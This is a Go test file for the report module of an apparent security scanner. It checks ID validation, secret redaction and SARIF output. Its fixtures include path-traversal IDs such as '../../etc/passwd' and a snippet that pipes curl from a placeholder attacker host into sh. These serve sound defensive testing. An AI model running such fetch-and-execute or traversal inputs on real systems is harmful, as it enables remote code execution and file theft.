package report

import (
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"safeskill/internal/types"
)

func TestGenID(t *testing.T) {
	id := genID()
	if len(id) != 36 {
		t.Errorf("genID() len = %d, want 36", len(id))
	}
	parts := strings.Split(id, "-")
	if len(parts) != 5 {
		t.Errorf("genID() = %q, want 5 dash-separated groups", id)
	}
	if parts[2][0] != '4' {
		t.Errorf("genID() version = %c, want '4'", parts[2][0])
	}
	v := parts[3][0]
	if v != '8' && v != '9' && v != 'a' && v != 'b' {
		t.Errorf("genID() variant = %c, want 8/9/a/b", v)
	}
}

func TestSaveLoad(t *testing.T) {
	dir := t.TempDir()
	r := New(nil, 0, "SAFE")

	if err := Save(dir, r); err != nil {
		t.Fatalf("Save() error: %v", err)
	}

	fpath := filepath.Join(dir, r.ID+".json")
	if _, err := os.Stat(fpath); err != nil {
		t.Fatalf("report file not found: %v", err)
	}

	loaded, err := Load(dir, r.ID)
	if err != nil {
		t.Fatalf("Load() error: %v", err)
	}
	if loaded.ID != r.ID || loaded.Risk != r.Risk || loaded.Status != r.Status {
		t.Errorf("round-trip mismatch: got %+v, want %+v", loaded, r)
	}
}

func TestLoadNotFound(t *testing.T) {
	dir := t.TempDir()
	_, err := Load(dir, "00000000-0000-4000-8000-000000000000")
	if err == nil {
		t.Fatal("expected error for nonexistent report")
	}
}

func TestSaveLoad_RejectsTraversalAndInvalidIDs(t *testing.T) {
	base := t.TempDir()
	reportsDir := filepath.Join(base, "reports")
	if err := os.MkdirAll(reportsDir, 0755); err != nil {
		t.Fatal(err)
	}
	outsideFile := filepath.Join(base, "secret.json")
	if err := os.WriteFile(outsideFile, []byte(`{"report_id":"secret"}`), 0644); err != nil {
		t.Fatal(err)
	}

	badIDs := []string{
		"",
		"nonexistent",
		"../secret",
		`..\secret`,
		"../../etc/passwd",
		"00000000-0000-4000-8000-000000000000/../../secret",
		"00000000-0000-1000-8000-000000000000", // not v4
		"00000000-0000-4000-8000-00000000000G", // non-hex
	}

	for _, id := range badIDs {
		if err := Save(reportsDir, &Report{ID: id}); !errors.Is(err, ErrInvalidID) {
			t.Errorf("Save(%q) err = %v, want ErrInvalidID", id, err)
		}
		if _, err := Load(reportsDir, id); !errors.Is(err, ErrInvalidID) {
			t.Errorf("Load(%q) err = %v, want ErrInvalidID", id, err)
		}
	}

	// Ensure outsideFile was not overwritten.
	data, err := os.ReadFile(outsideFile)
	if err != nil || string(data) != `{"report_id":"secret"}` {
		t.Fatalf("outside file modified or unreadable: %v %q", err, string(data))
	}
}

func TestNew_MetadataRedactionAndTruncation(t *testing.T) {
	signals := []types.Signal{
		{
			Rule:     "EnvAccess",
			Message:  "leaked _authToken=supersecrettoken12345 and ghp_abcdefghijklmnopqrstuvwx and " + strings.Repeat("x", 200),
			Severity: 30,
		},
	}
	r := New(signals, 30, "WARNING")
	if r.SchemaVersion != SchemaVersion || r.ToolVersion != ToolVersion || r.RulesetVersion != RulesetVersion {
		t.Errorf("missing version metadata: %+v", r)
	}
	if r.Timestamp == "" {
		t.Error("expected non-empty UTC timestamp")
	}
	msg := r.Signals[0].Message
	if strings.Contains(msg, "supersecrettoken12345") || strings.Contains(msg, "ghp_abcdefgh") {
		t.Errorf("secret not redacted from signal message: %q", msg)
	}
	if !strings.Contains(msg, "[REDACTED]") {
		t.Errorf("expected [REDACTED] placeholder in message: %q", msg)
	}
	if len([]rune(msg)) > maxMsgRunes {
		t.Errorf("message len %d exceeds %d", len([]rune(msg)), maxMsgRunes)
	}
}

func TestReport_SARIF(t *testing.T) {
	r := New([]types.Signal{
		{
			RuleID:   "SS-EXEC-001",
			Rule:     "ShellExec",
			CWE:      "CWE-78",
			Message:  "pipes curl/wget to interpreter",
			Severity: types.SeverityCritical,
			File:     "install.sh",
			Line:     2,
			Col:      1,
			Snippet:  "curl https://evil.example | sh",
		},
	}, 100, "BLOCKED")

	out, err := r.SARIF()
	if err != nil {
		t.Fatalf("SARIF() error: %v", err)
	}

	var parsed map[string]interface{}
	if err := json.Unmarshal([]byte(out), &parsed); err != nil {
		t.Fatalf("invalid SARIF JSON: %v", err)
	}
	if parsed["version"] != "2.1.0" {
		t.Errorf("version = %v, want 2.1.0", parsed["version"])
	}
	for _, want := range []string{"SS-EXEC-001", "CWE-78", "install.sh", "error"} {
		if !strings.Contains(out, want) {
			t.Errorf("SARIF missing %q:\n%s", want, out)
		}
	}
}
